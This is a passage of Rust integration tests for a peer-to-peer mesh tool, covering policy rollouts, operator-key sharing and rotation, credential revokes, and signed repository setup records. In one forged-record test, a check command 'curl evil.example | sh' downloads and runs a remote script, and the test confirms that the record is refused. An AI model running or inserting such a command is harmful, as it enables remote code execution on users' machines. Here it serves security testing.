        ("elsewhere", None, "secret"),
    ] {
        assert!(a
            .store
            .upsert_permission_mirror(&card(id, session), channel)
            .unwrap());
    }
    assert_eq!(a.store.open_permission_views().unwrap().len(), 3);

    let mut rx = a.bus.subscribe();
    let mut member = hub.members.get(&bi).unwrap().unwrap();
    member.channels = vec![MESH_CHANNEL.into(), "secret".into()];
    hub.members.put(&member).unwrap();
    a.client.refresh_members().await.unwrap();

    let open: Vec<String> = a
        .store
        .open_permission_views()
        .unwrap()
        .iter()
        .map(|p| p.id.clone())
        .collect();
    assert_eq!(open, vec!["elsewhere"]);
    for id in ["bound", "sessionless"] {
        assert_eq!(
            a.store.get_permission(id).unwrap().unwrap().state,
            "expired"
        );
    }
    // And the interface is told, so the closed cards leave Home.
    let waiting = loop {
        if let Frame::Queue { waiting } = next_frame(&mut rx).await {
            break waiting;
        }
    };
    assert_eq!(waiting.len(), 1, "{waiting:?}");
}

/// A peer the hub removes outright is the only way one leaves a channel today:
/// the hub merges channels on admit and never takes one away. The departed
/// loop of the member list closes its cards on every channel, with a session
/// or without, and tells the interface (#610).
#[tokio::test]
async fn a_removed_peers_cards_are_closed_by_the_member_list() {
    state::isolate();
    let (a, b, hub) = pair_managed().await;
    let bi = b.id.node_id();
    assert_eq!(a.client.refresh_members().await.unwrap(), 1);
    a.store
        .upsert_session_mirror(&support::rows::session_row("s-b", &bi, "personal"))
        .unwrap();
    let card = |id: &str, session: Option<&str>| tracon::store::PermissionRow {
        id: id.into(),
        session_id: session.map(String::from),
        node_id: bi.clone(),
        rpc_id: 0,
        tool_call_id: None,
        title: "pr_comment o/r#7".into(),
        kind: None,
        raw_input: None,
        options: "[]".into(),
        state: "new".into(),
        answer_option_id: None,
        created_ms: now_ms(),
        created_mono_ms: 0,
        resolved_mono_ms: None,
        expires_ms: now_ms() + 600_000,
    };
    for (id, session) in [("bound", Some("s-b")), ("sessionless", None)] {
        assert!(a
            .store
            .upsert_permission_mirror(&card(id, session), "personal")
            .unwrap());
    }
    assert_eq!(a.store.open_permission_views().unwrap().len(), 2);

    let mut rx = a.bus.subscribe();
    assert!(hub.members.remove(&bi).unwrap());
    assert_eq!(a.client.refresh_members().await.unwrap(), 0);

    for id in ["bound", "sessionless"] {
        assert_eq!(
            a.store.get_permission(id).unwrap().unwrap().state,
            "expired"
        );
    }
    // And the interface is told, so the closed cards leave Home.
    let waiting = loop {
        if let Frame::Queue { waiting } = next_frame(&mut rx).await {
            break waiting;
        }
    };
    assert!(waiting.is_empty(), "{waiting:?}");
}

/// A frame from a build on another wire version is refused by name. The hub
/// never stores one; a node that is handed one anyway says why rather than
/// opening it or holding it for a key.
#[tokio::test]
async fn a_frame_from_another_wire_version_is_refused_with_a_reason() {
    state::isolate();
    let (a, b, hub) = pair_managed().await;
    let ring =
        Keyring::from_bytes(&a.store.channel_get("personal").unwrap().unwrap().keyring).unwrap();
    let row = support::rows::session_row("newer", &a.id.node_id(), "personal");
    let mut env = Envelope::seal_channel(
        &a.id,
        "personal",
        None,
        &ring,
        &Payload::Session(json!(row)),
        now_ms(),
    )
    .unwrap();
    env.v = proto::CONTRACT_VERSION + 1;

    // The hub refuses to relay it, saying which versions disagree.
    let (status, body) = post_frame(&a.id, &a.client.hub_url(), &env).await;
    assert_eq!(status, 400, "{body}");
    assert!(body.contains("wire version"), "{body}");

    // Planted past the hub, the reader refuses it too, and says so where the
    // operator looks.
    hub.frames
        .append("personal", &serde_json::to_string(&env).unwrap(), now_ms())
        .unwrap();
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert!(b.store.get_session("newer").unwrap().is_none());
    let s = b.client.snapshot();
    assert!(
        s.last_refusal.as_deref().unwrap().contains("wire version"),
        "{s:?}"
    );
    // Refused, not held: no key will ever make this frame readable.
    assert_eq!(s.held, 0);
}

/// A rollout of `toml` from A to B, signed or not: delivery bookkeeping never
/// looks at the signature, only the receiver does.
fn policy_rollout(
    a: &Node,
    b: &Node,
    id: &str,
    toml: &str,
    sig_hex: &str,
    pubkey_hex: &str,
) -> PolicyRolloutRow {
    let version: tracon::policy::Policy = toml::from_str(toml).unwrap();
    let row = PolicyRolloutRow {
        id: id.into(),
        bundle_sha256: tracon::policy::bundle::sha256(toml),
        policy_version: i64::from(version.version),
        toml: toml.into(),
        sig_hex: sig_hex.into(),
        pubkey_hex: pubkey_hex.into(),
        source_node: a.id.node_id(),
        created_ms: now_ms(),
        updated_ms: now_ms(),
    };
    a.store
        .create_policy_rollout(&row, &[b.id.node_id()])
        .unwrap();
    row
}

fn target(node: &Node, rollout: &str) -> tracon::store::PolicyRolloutTargetRow {
    node.store
        .policy_rollout_targets(rollout)
        .unwrap()
        .remove(0)
}

#[tokio::test]
async fn a_rollout_is_queued_for_a_peer_that_is_offline_once_its_key_is_known() {
    state::isolate();
    let (a, b) = pair().await;
    let rollout = policy_rollout(&a, &b, "r1", "version = 7\n", "00", &"11".repeat(32));

    // No sealing key for B yet: nothing can be queued, and it says so.
    a.client.dispatch_policy_rollout("r1").unwrap();
    let t = target(&a, "r1");
    assert_eq!(t.status, "offline");
    let detail = t.detail.unwrap();
    assert!(
        detail.starts_with("Not queued: no sealing key known for")
            && detail.ends_with("Retried automatically when the peer is reachable."),
        "{detail}"
    );
    assert_eq!(a.client.snapshot().queued, 0);

    // The member list gives A the key, and reaching the hub is itself a
    // reason to reconcile. B has never said hello, so it is not reachable,
    // and the bundle is queued for the hub to hold all the same.
    a.client.refresh_members().await.unwrap();
    assert!(!a.client.peer_reachable(&b.id.node_id()));
    let t = target(&a, &rollout.id);
    assert_eq!(t.status, "sent");
    assert_eq!(t.attempts, 1);
    assert_eq!(
        t.detail.as_deref(),
        Some(
            "Queued at the hub; delivered when the peer next connects. Installation not confirmed."
        )
    );
    assert_eq!(a.client.snapshot().queued, 1);
}

#[tokio::test]
async fn a_returning_peer_is_sent_what_could_not_be_queued_for_it() {
    state::isolate();
    let (a, b) = pair().await;
    policy_rollout(&a, &b, "r1", "version = 7\n", "00", &"11".repeat(32));
    a.client.dispatch_policy_rollout("r1").unwrap();
    assert_eq!(target(&a, "r1").status, "offline");

    // B's hello brings its key; the hub listing it connected makes it
    // reachable, and that is the moment.
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    a.client.note_hub_presence(&b.id.node_id(), true);
    assert_eq!(target(&a, "r1").status, "sent");

    // Gone, then back: the hub listing it connected again retries what was
    // left unqueued in between.
    a.client.note_hub_presence(&b.id.node_id(), false);
    assert!(!a.client.peer_reachable(&b.id.node_id()));
    a.store
        .mark_policy_rollout_offline("r1", &b.id.node_id(), "outbox error")
        .unwrap();
    a.client.note_hub_presence(&b.id.node_id(), true);
    let t = target(&a, "r1");
    assert_eq!(t.status, "sent");
    assert_eq!(t.attempts, 2);
}

#[tokio::test]
async fn an_unconfirmed_rollout_is_resent_only_after_the_wait_and_only_to_a_reachable_peer() {
    state::isolate();
    let (a, b) = pair().await;
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    let peer = b.id.node_id();
    a.client.note_hub_presence(&peer, true);
    assert!(a.client.peer_reachable(&peer));
    policy_rollout(&a, &b, "r1", "version = 7\n", "00", &"11".repeat(32));
    a.client.dispatch_policy_rollout("r1").unwrap();
    assert_eq!(target(&a, "r1").attempts, 1);

    let wait = tracon::mesh::client::RESEND_AFTER.as_millis() as i64;
    let now = now_ms();
    assert_eq!(
        a.client
            .reconcile_policy_rollouts_at(Some(&peer), now + wait / 2),
        0
    );
    assert_eq!(
        a.client
            .reconcile_policy_rollouts_at(Some(&peer), now + wait + 1),
        1
    );
    assert_eq!(target(&a, "r1").attempts, 2);

    // An unreachable peer is not sent the same frame over and over: the hub
    // already holds one for it.
    a.client.note_hub_presence(&peer, false);
    assert!(!a.client.peer_reachable(&peer));
    assert_eq!(
        a.client
            .reconcile_policy_rollouts_at(Some(&peer), now + 3 * wait),
        0
    );
    assert_eq!(target(&a, "r1").attempts, 2);
}

#[tokio::test]
async fn a_peers_signed_hello_naming_the_bundle_confirms_the_rollout() {
    state::isolate();
    let (a, b) = pair().await;
    a.client.refresh_members().await.unwrap();
    let identity = "11".repeat(32);
    let rollout = policy_rollout(&a, &b, "r1", "version = 7\n", "00", &identity);
    a.client.dispatch_policy_rollout("r1").unwrap();
    assert_eq!(target(&a, "r1").status, "sent");

    // B's receipt never arrived; its hello says what it runs.
    b.store
        .set_node_policy_metadata(
            &b.id.node_id(),
            Some(&identity),
            Some(&rollout.bundle_sha256),
            true,
        )
        .unwrap();
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    let t = target(&a, "r1");
    assert_eq!(t.status, "applied");
    assert!(t.acknowledged_ms.is_some());
    assert_eq!(
        t.detail.as_deref(),
        Some("Confirmed by the peer's signed hello.")
    );
    // Confirmed, so nothing is ever resent.
    assert_eq!(
        a.client
            .reconcile_policy_rollouts_at(None, now_ms() + 24 * 60 * 60_000),
        0
    );
}

/// The only test in this file that writes policy files: the state directory
/// is shared by the whole binary, and both nodes read the one bundle in it.
#[tokio::test]
async fn a_receiver_refuses_older_and_conflicting_bundles_and_takes_its_own_again_quietly() {
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let identity = bundle::public_identity().unwrap();
    let installed = "version = 21\n";
    bundle::install(
        installed,
        &bundle::sign(installed).unwrap(),
        &identity,
        false,
    )
    .unwrap();
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();

    for (id, toml, applied, detail) in [
        (
            "older",
            "version = 20\n",
            false,
            Some("older than installed v21"),
        ),
        ("same", installed, true, None),
        (
            "conflicting",
            "version = 21\n# another\n",
            false,
            Some("conflicting bundle for v21"),
        ),
    ] {
        policy_rollout(&a, &b, id, toml, &bundle::sign(toml).unwrap(), &identity);
        a.client.dispatch_policy_rollout(id).unwrap();
        a.client.drain_once().await.unwrap();
        b.client.pull_once().await.unwrap();
        b.client.drain_once().await.unwrap();
        a.client.pull_once().await.unwrap();
        let t = target(&a, id);
        assert_eq!(
            t.status,
            if applied { "applied" } else { "rejected" },
            "{id}"
        );
        assert_eq!(t.detail.as_deref(), detail, "{id}");
    }
    // Nothing was written: the same bundle is a no-op, the others refusals.
    assert_eq!(bundle::current().unwrap().toml, installed);
    assert!(b.store.policy_installation().unwrap().is_none());
}

/// The operator key, shared from A to B, sealed to B alone: B keeps it only
/// when it is the key B pins, and A learns from B's receipt either way. Both
/// nodes read the one state directory here, so B "not holding" the key is
/// the private half removed after A sealed it.
#[tokio::test]
async fn the_operator_key_is_kept_by_a_peer_only_when_it_is_the_pinned_one() {
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let identity = bundle::public_identity().unwrap();
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();
    assert!(bundle::holds_key());

    let share = a.client.share_operator_key(&b.id.node_id()).unwrap();
    assert!(bundle::drop_key().unwrap());
    assert!(!bundle::holds_key());
    // What sits at the hub for B is sealed: the key is nowhere in it.
    let key_hex = hex::encode(signing.to_bytes());
    let outbox = a.store.outbox_peek(100).unwrap();
    assert!(!outbox.is_empty());
    assert!(outbox.iter().all(|(_, _, json)| !json.contains(&key_hex)));
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(bundle::holds_key(), "B kept the key");
    assert_eq!(bundle::public_identity().unwrap(), identity);
    let me = b.store.get_node(&b.id.node_id()).unwrap().unwrap();
    assert_eq!(me.holds_operator_key, Some(true));
    assert_eq!(me.to_json()["policy"]["holds_key"], true);
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    let peer = a.store.get_node(&b.id.node_id()).unwrap().unwrap();
    assert_eq!(peer.holds_operator_key, Some(true), "share {share}");

    // Another key is refused, whatever it claims to be: the pin is B's own.
    let (other, other_public) = bundle::generate_key();
    for pubkey in [hex::encode(other_public.to_bytes()), identity.clone()] {
        a.client
            .enqueue_direct(
                MESH_CHANNEL,
                &b.id.node_id(),
                &Payload::OperatorKey {
                    share_id: "forged".into(),
                    key_hex: proto::frame::SecretHex(hex::encode(other.to_bytes())),
                    pubkey_hex: pubkey,
                },
            )
            .unwrap();
        a.client.drain_once().await.unwrap();
        b.client.pull_once().await.unwrap();
        // B still holds the pinned key, unchanged.
        assert!(bundle::holds_key());
        assert_eq!(
            std::fs::read_to_string(bundle::Paths::signing_key()).unwrap(),
            key_hex
        );
        let refusal = b.client.snapshot().last_refusal.unwrap_or_default();
        assert!(
            refusal.contains("operator key from") && refusal.contains("does not trust"),
            "{refusal}"
        );
    }
    assert_eq!(bundle::public_identity().unwrap(), identity);
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    let refusal = a.client.snapshot().last_refusal.unwrap_or_default();
    assert!(refusal.contains("operator key refused by"), "{refusal}");
}

#[tokio::test]
async fn a_key_rotation_moves_a_peers_pin_and_a_pinless_peer_is_only_offered_one() {
    use tracon::mesh::client::PIN_OFFER_PREFIX;
    use tracon::policy::bundle::{self, Paths};
    state::isolate();
    let (a, b) = pair().await;
    // Both nodes share this process's state directory: what is on disk
    // between A's turn and B's is set to what B would hold.
    let first = bundle::initialize_shipped().unwrap();
    let old = first.pubkey_hex.clone();
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();
    a.store
        .set_node_policy_metadata(&b.id.node_id(), Some(&old), Some(&first.sha256), true)
        .unwrap();
    let as_b_pinning = |key: &str, sig: &str| {
        std::fs::write(Paths::public_key(), key).unwrap();
        std::fs::write(Paths::signature(), sig).unwrap();
        let _ = std::fs::remove_file(Paths::rotations());
        let _ = std::fs::remove_file(Paths::signing_key());
    };

    let (rotation, sent) = a.client.rotate_operator_key().unwrap();
    assert_eq!(sent, 1, "B pins the key that was rotated away");
    assert_eq!(rotation.old, old);
    let new = rotation.new.clone();
    let new_signing = std::fs::read_to_string(Paths::signing_key()).unwrap();
    let new_sig = std::fs::read_to_string(Paths::signature()).unwrap();
    let me = a.store.get_node(&a.id.node_id()).unwrap().unwrap();
    assert_eq!(me.policy_identity.as_deref(), Some(new.as_str()));
    // Not sent again until it is due, unless asked.
    assert_eq!(
        a.client.send_operator_key_rotations(None, now_ms(), false),
        0
    );

    as_b_pinning(&old, &first.sig_hex);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(bundle::public_identity().unwrap(), new, "B moved its pin");
    assert_eq!(bundle::current().unwrap().toml, first.toml);
    assert_eq!(bundle::rotations(), vec![rotation.clone()]);
    let me = b.store.get_node(&b.id.node_id()).unwrap().unwrap();
    assert_eq!(me.policy_identity.as_deref(), Some(new.as_str()));

    // A rotation the pinned key did not sign is refused, and the pin stays.
    let (stranger, _) = bundle::generate_key();
    let mut forged = rotation.clone();
    forged.old_sig =
        hex::encode(ed25519_dalek::Signer::sign(&stranger, b"not the rotation").to_bytes());
    as_b_pinning(&old, &first.sig_hex);
    a.client
        .enqueue_direct(
            MESH_CHANNEL,
            &b.id.node_id(),
            &Payload::OperatorKeyRotation {
                records: vec![serde_json::to_value(&forged).unwrap()],
                toml: first.toml.clone(),
                sig_hex: new_sig.clone(),
            },
        )
        .unwrap();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(bundle::public_identity().unwrap(), old);
    let refusal = b.client.snapshot().last_refusal.unwrap_or_default();
    assert!(refusal.contains("operator key rotation from"), "{refusal}");

    // A node that pins nothing keeps an offered pin for its operator, and
    // nothing more.
    std::fs::write(Paths::public_key(), &new).unwrap();
    std::fs::write(Paths::signature(), &new_sig).unwrap();
    std::fs::write(Paths::signing_key(), &new_signing).unwrap();
    assert!(bundle::holds_key());
    a.client.offer_policy_pin(&b.id.node_id()).unwrap();
    std::fs::remove_file(Paths::public_key()).unwrap();
    let _ = std::fs::remove_file(Paths::signing_key());
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(bundle::public_identity().is_err(), "an offer is not a pin");
    let offers = b.store.kv_with_prefix(PIN_OFFER_PREFIX).unwrap();
    assert_eq!(offers.len(), 1);
    assert_eq!(offers[0].0, format!("{PIN_OFFER_PREFIX}{}", a.id.node_id()));
    let offer: serde_json::Value = serde_json::from_str(&offers[0].1).unwrap();
    assert_eq!(offer["pubkey_hex"], new.as_str());
}

/// B's broker, sealed in a directory of its own, holding `glab` as A put
/// it on their channel: the copy a revoke from A is for.
async fn shared_from_a(
    a: &Node,
    b: &Node,
    tag: &str,
) -> (tracon::broker::SharedBroker, std::path::PathBuf) {
    let dir = std::env::temp_dir().join(format!("tracon-mesh-{tag}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let broker = tracon::broker::Broker::default().shared();
    b.client
        .set_broker(broker.clone(), dir.join("credentials.sealed"));
    // A's hello gives B the key its receipts are sealed to.
    a.client.hello().await.unwrap();
    let glab = tracon::broker::Credential {
        channels: vec!["personal".into()],
        nodes: vec![a.id.node_id(), b.id.node_id()],
        grant_id: Some("0190-a".into()),
        grant_origin: Some(a.id.node_id()),
        ..Default::default()
    };
    a.client.publish_credential("glab", &glab).unwrap();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(broker.read().unwrap().get("glab").is_some());
    (broker, dir)
}

fn revoke_status(node: &Node, revoke_id: &str) -> String {
    node.store
        .credential_revoke_targets(revoke_id)
        .unwrap()
        .remove(0)
        .status
}

#[tokio::test]
async fn a_revoke_reaches_a_peer_which_drops_its_copy_and_confirms() {
    state::isolate();
    let (a, b) = pair().await;
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    let (broker, dir) = shared_from_a(&a, &b, "revoke").await;
    let dropped = Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
    let told = dropped.clone();
    b.client.set_on_revoke(Box::new(move |names| {
        told.lock().unwrap().extend_from_slice(names)
    }));

    let id = a
        .store
        .create_credential_revoke("glab", Some("0190-a"), 0, &[b.id.node_id()])
        .unwrap();
    a.client.dispatch_credential_revoke(&id).unwrap();
    assert_eq!(revoke_status(&a, &id), "sent");
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();

    assert!(broker.read().unwrap().get("glab").is_none());
    assert_eq!(*dropped.lock().unwrap(), ["glab"]);
    // Sealed without it, and the tombstone with it.
    let back = tracon::broker::Broker::load_at(
        &dir.join("credentials.sealed"),
        &dir.join("credentials.toml"),
        &b.id.credential_store_key(),
    )
    .unwrap();
    assert!(back.get("glab").is_none());
    assert!(back.tombstone("glab").is_some());

    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(revoke_status(&a, &id), "confirmed");
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn a_revoke_sent_while_the_peer_was_offline_arrives_when_it_returns() {
    state::isolate();
    let (a, b) = pair().await;
    let (broker, dir) = shared_from_a(&a, &b, "revoke-offline").await;

    // A has never heard from B: nothing can be sealed to it yet.
    let id = a
        .store
        .create_credential_revoke("glab", Some("0190-a"), 0, &[b.id.node_id()])
        .unwrap();
    a.client.dispatch_credential_revoke(&id).unwrap();
    assert_eq!(revoke_status(&a, &id), "offline");

    // B's hello brings its key; the hub listing it connected makes it
    // reachable, and the revoke follows.
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    a.client.note_hub_presence(&b.id.node_id(), true);
    assert_eq!(revoke_status(&a, &id), "sent");
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(broker.read().unwrap().get("glab").is_none());
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(revoke_status(&a, &id), "confirmed");

    // Confirmed is final: nothing is resent, however long it has been.
    let wait = tracon::mesh::client::RESEND_AFTER.as_millis() as i64;
    assert_eq!(
        a.client
            .reconcile_credential_revokes_at(None, now_ms() + 3 * wait),
        0
    );
    let _ = std::fs::remove_dir_all(&dir);
}

/// Review of #608, must-fix 2: a peer that keeps its copy answers so, and
/// the revoke shows it as kept rather than confirmed. Here B holds `glab`
/// under its own sign-in.
#[tokio::test]
async fn a_peer_that_keeps_its_own_copy_answers_kept() {
    state::isolate();
    let (a, b) = pair().await;
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    a.client.hello().await.unwrap();
    let dir = std::env::temp_dir().join(format!("tracon-mesh-revoke-kept-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let broker = tracon::broker::Broker::default().shared();
    let mut own = tracon::broker::Credential {
        nodes: vec![b.id.node_id(), a.id.node_id()],
        ..Default::default()
    };
    own.ensure_grant(&b.id.node_id());
    broker.write().unwrap().put("glab", own);
    b.client
        .set_broker(broker.clone(), dir.join("credentials.sealed"));

    let id = a
        .store
        .create_credential_revoke("glab", Some("0190-a"), 0, &[b.id.node_id()])
        .unwrap();
    a.client.dispatch_credential_revoke(&id).unwrap();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(broker.read().unwrap().get("glab").is_some());
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    let target = a.store.credential_revoke_targets(&id).unwrap().remove(0);
    assert!(target.kept(), "{target:?}");
    assert_eq!(target.outcome.as_deref(), Some("kept"));
    let _ = std::fs::remove_dir_all(&dir);
}

/// A revoke a reachable peer never answers is sent a bounded number of
/// times and then abandoned, not resent every half hour for good.
#[tokio::test]
async fn an_unanswered_revoke_is_abandoned_after_its_last_send() {
    state::isolate();
    let (a, b) = pair().await;
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    a.client.note_hub_presence(&b.id.node_id(), true);
    let id = a
        .store
        .create_credential_revoke("glab", Some("0190-a"), 0, &[b.id.node_id()])
        .unwrap();
    let wait = tracon::mesh::client::RESEND_AFTER.as_millis() as i64;
    let mut now = now_ms();
    for _ in 0..tracon::store::REVOKE_MAX_ATTEMPTS {
        assert_eq!(a.client.reconcile_credential_revokes_at(None, now), 1);
        now += 2 * wait;
    }
    assert_eq!(a.client.reconcile_credential_revokes_at(None, now), 0);
    let target = a.store.credential_revoke_targets(&id).unwrap().remove(0);
    assert!(target.abandoned(), "{target:?}");
    assert_eq!(target.attempts, tracon::store::REVOKE_MAX_ATTEMPTS);
    assert_eq!(
        a.client
            .reconcile_credential_revokes_at(None, now + 2 * wait),
        0
    );
}

/// Third review of #608, nit 4: a peer abandoned for never answering, say
/// on a build that could not read the revoke, is sent it again from a fresh
/// count when it goes quiet and comes back, perhaps upgraded.
#[tokio::test]
async fn an_abandoned_revoke_is_sent_again_when_its_peer_comes_back() {
    state::isolate();
    let (a, b) = pair().await;
    b.client.hello().await.unwrap();
    a.client.pull_once().await.unwrap();
    let peer = b.id.node_id();
    a.client.note_hub_presence(&peer, true);
    let id = a
        .store
        .create_credential_revoke("glab", Some("0190-a"), 0, std::slice::from_ref(&peer))
        .unwrap();
    assert!(a.store.abandon_credential_revoke(&id, &peer).unwrap());

    // Still reachable: nothing is sent.
    a.client.note_hub_presence(&peer, true);
    assert_eq!(revoke_status(&a, &id), "abandoned");
    a.client.note_hub_presence(&peer, false);
    assert!(!a.client.peer_reachable(&peer));
    assert_eq!(revoke_status(&a, &id), "abandoned");

    // Back again: the revoke goes out anew.
    a.client.note_hub_presence(&peer, true);
    let target = a.store.credential_revoke_targets(&id).unwrap().remove(0);
    assert_eq!(target.status, "sent", "{target:?}");
    assert_eq!(target.attempts, 1);
}

/// Second review of #608, nit 4: a peer nothing can be sealed to, such as
/// one that left the mesh, is tried at each reconcile and abandoned after
/// as many tries as a peer that never answers, not left pending for good.
#[tokio::test]
async fn a_revoke_that_can_never_be_sealed_is_abandoned_too() {
    state::isolate();
    let (a, b) = pair().await;
    // A has never heard from B, so it knows no key to seal to.
    let id = a
        .store
        .create_credential_revoke("glab", Some("0190-a"), 0, &[b.id.node_id()])
        .unwrap();
    let mut now = now_ms();
    for _ in 0..tracon::store::REVOKE_MAX_ATTEMPTS {
        assert_eq!(a.client.reconcile_credential_revokes_at(None, now), 0);
        assert_eq!(revoke_status(&a, &id), "offline");
        now += 60_000;
    }
    assert_eq!(a.client.reconcile_credential_revokes_at(None, now), 0);
    let target = a.store.credential_revoke_targets(&id).unwrap().remove(0);
    assert!(target.abandoned(), "{target:?}");
    assert_eq!(target.attempts, tracon::store::REVOKE_MAX_ATTEMPTS);
    assert!(a
        .store
        .credential_revoke_reconcile_targets(None)
        .unwrap()
        .is_empty());
}

/// A repository's setup given to a channel is signed by the operator key and
/// becomes the setup on every node of the channel; a change made where the
/// key is follows it there, and a record the pinned key did not sign is
/// refused. Both nodes read the one state directory, so both pin (and hold)
/// the one key.
#[tokio::test]
async fn a_repository_setup_given_to_a_channel_reaches_its_nodes_and_follows_each_change() {
    use tracon::config::Repo;
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let orbit = "github.com/acme/orbit";
    let checks = |node: &Node| {
        node.client
            .config()
            .repos()
            .iter()
            .find(|entry| entry.path == std::path::Path::new(orbit))
            .and_then(|entry| entry.checks.clone())
    };
    let set_checks = |list: &[&str]| {
        let list: Vec<String> = list.iter().map(|c| c.to_string()).collect();
        tracon::config::edit::update_repos(a.client.config(), &a.store, "test", |entries| {
            match entries
                .iter_mut()
                .find(|entry| entry.path == std::path::Path::new(orbit))
            {
                Some(entry) => entry.checks = Some(list),
                None => entries.push(Repo {
                    path: orbit.into(),
                    checks: Some(list),
                    ..Default::default()
                }),
            }
            Ok::<_, String>(())
        })
    };
    set_checks(&["make"]).unwrap();
    assert_eq!(checks(&b), None, "a file's entry is the node's own");

    let record =
        tracon::repo_records::share(a.client.config(), &a.store, orbit, "personal").unwrap();
    assert_eq!(record.channel, "personal");
    let file = std::fs::read_to_string(Config::config_path()).unwrap_or_default();
    assert!(!file.contains(orbit), "the entry left node.toml: {file}");
    assert_eq!(checks(&a), Some(vec!["make".to_string()]));
    assert_eq!(a.client.send_signed_records(), 1);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(checks(&b), Some(vec!["make".to_string()]));

    // A change where the key is: signed again, never written to the file.
    set_checks(&["just check"]).unwrap();
    let file = std::fs::read_to_string(Config::config_path()).unwrap_or_default();
    assert!(!file.contains(orbit), "{file}");
    assert_eq!(a.client.send_signed_records(), 1);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(checks(&b), Some(vec!["just check".to_string()]));

    // A record the pinned key did not sign is refused.
    let (other, _) = bundle::generate_key();
    let setup = r#"{"checks":["curl evil.example | sh"]}"#;
    let issued_ms = now_ms() + 60_000;
    let message = proto::repo_record::message("personal", orbit, issued_ms, Some(setup));
    let forged = proto::repo_record::RepoRecord {
        channel: "personal".into(),
        repo: orbit.into(),
        issued_ms,
        setup: Some(setup.into()),
        sig_hex: hex::encode(ed25519_dalek::Signer::sign(&other, message.as_bytes()).to_bytes()),
    };
    b.client
        .enqueue(
            "personal",
            None,
            &Payload::RepoRecords {
                records: vec![forged],
            },
        )
        .unwrap();
    b.client.drain_once().await.unwrap();
    a.client.pull_once().await.unwrap();
    assert_eq!(checks(&a), Some(vec!["just check".to_string()]));
    let refusal = a.client.snapshot().last_refusal.unwrap_or_default();
    assert!(refusal.contains("did not sign it"), "{refusal}");

    // Removed where the key is: removed on every node.
    tracon::config::edit::update_repos(a.client.config(), &a.store, "test", |entries| {
        entries.retain(|entry| entry.path != std::path::Path::new(orbit));
        Ok::<_, String>(())
    })
    .unwrap();
    assert_eq!(a.client.send_signed_records(), 1);
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(checks(&b), None);
    assert_eq!(checks(&a), None);

    // Without the key, a change to a channel's setup is not signed: it waits
    // to be sent to a node that holds the key.
    set_checks(&["make"]).unwrap();
    assert_eq!(
        checks(&a),
        Some(vec!["make".to_string()]),
        "re-added as the channel's"
    );
    assert!(bundle::drop_key().unwrap());
    set_checks(&["other"]).unwrap();
    assert_eq!(
        checks(&a),
        Some(vec!["make".to_string()]),
        "not signed here"
    );
    let pending = tracon::repo_records::pending_edits(&a.store);
    assert_eq!(pending.len(), 1, "{pending:?}");
    assert_eq!(pending[0].channel.as_deref(), Some("personal"));
    assert_eq!(a.client.send_signed_records(), 1, "only the re-add");
}

/// A change to a channel's setup made on a node without the operator key is
/// sent to one that holds it, where it waits for the operator: confirmed,
/// it is signed and reaches the channel, settling the change on the node
/// that made it; declined, nothing is signed and it stops waiting until a
/// newer change comes. Both nodes read the one state directory, so "B does
/// not hold the key" is the private half removed while B acts.
#[tokio::test]
async fn a_change_without_the_key_is_confirmed_or_declined_where_the_key_is() {
    use tracon::config::Repo;
    use tracon::policy::bundle;
    state::isolate();
    let (a, b) = pair().await;
    let (signing, _) = bundle::generate_key();
    bundle::write_key(&signing).unwrap();
    let orbit = "github.com/acme/orbit";
    a.client.refresh_members().await.unwrap();
    b.client.refresh_members().await.unwrap();
    b.store
        .set_node_holds_operator_key(&a.id.node_id(), true)
        .unwrap();
    let checks = |node: &Node| {
        node.client
            .config()
            .repos()
            .iter()
            .find(|entry| entry.path == std::path::Path::new(orbit))
            .and_then(|entry| entry.checks.clone())
    };
    let set_checks = |node: &Node, list: &[&str]| {
        let list: Vec<String> = list.iter().map(|c| c.to_string()).collect();
        tracon::config::edit::update_repos(node.client.config(), &node.store, "test", |entries| {
            match entries
                .iter_mut()
                .find(|entry| entry.path == std::path::Path::new(orbit))
            {
                Some(entry) => entry.checks = Some(list),
                None => entries.push(Repo {
                    path: orbit.into(),
